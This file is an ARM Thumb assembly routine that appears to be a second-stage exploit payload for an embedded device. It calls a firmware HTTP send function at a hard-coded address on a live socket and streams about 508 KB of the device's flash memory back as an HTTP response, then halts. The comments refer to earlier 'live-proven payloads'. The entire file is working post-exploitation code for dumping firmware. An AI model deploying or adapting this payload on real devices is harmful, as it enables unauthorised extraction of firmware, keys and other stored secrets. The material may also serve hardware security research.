.syntax unified
.thumb
.section .text.stage2_http_dump_flash_live_8c,"ax",%progbits
.global stage2_http_dump_flash_live_8c
.type stage2_http_dump_flash_live_8c,%function
.thumb_func
stage2_http_dump_flash_live_8c:
    @ The high byte of the encoded connection is a live value, not a boot
    @ constant.  Read it on every call, as the two live-proven payloads do.
    push  {r3, r4, r5, r6, r7, lr}
    ldr   r10, =0x00417a9d        @ taos_http_sendData (Thumb entry)
    ldr   r0, =0x2001a93c
    ldr   r0, [r0]
    movs  r1, #2
    orrs  r0, r1                  @ live encoded family | live socket id 2
    adr   r1, header
    ldr   r2, =header_end-header
    movs  r3, #0
    movs  r7, #1
    sub   sp, #8
    str   r7, [sp]
    blx   r10
    add   sp, #8

    ldr   r4, =0x00404000        @ next flash address
    ldr   r5, =1024              @ bytes per call
    ldr   r6, =496               @ total 507904 bytes
next_chunk:
    ldr   r0, =0x2001a93c
    ldr   r0, [r0]
    movs  r1, #2
    orrs  r0, r1
    mov   r1, r4
    mov   r2, r5
    movs  r3, #0
    sub   sp, #8
    str   r7, [sp]
    blx   r10
    add   sp, #8
    add   r4, r4, r5
    subs  r6, #1
    bne   next_chunk
halt:
    b     halt
    .align 2
header:
    .ascii "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: 507904\r\nConnection: close\r\n\r\n"
header_end:
    .align 2
.ltorg
.size stage2_http_dump_flash_live_8c, .-stage2_http_dump_flash_live_8c
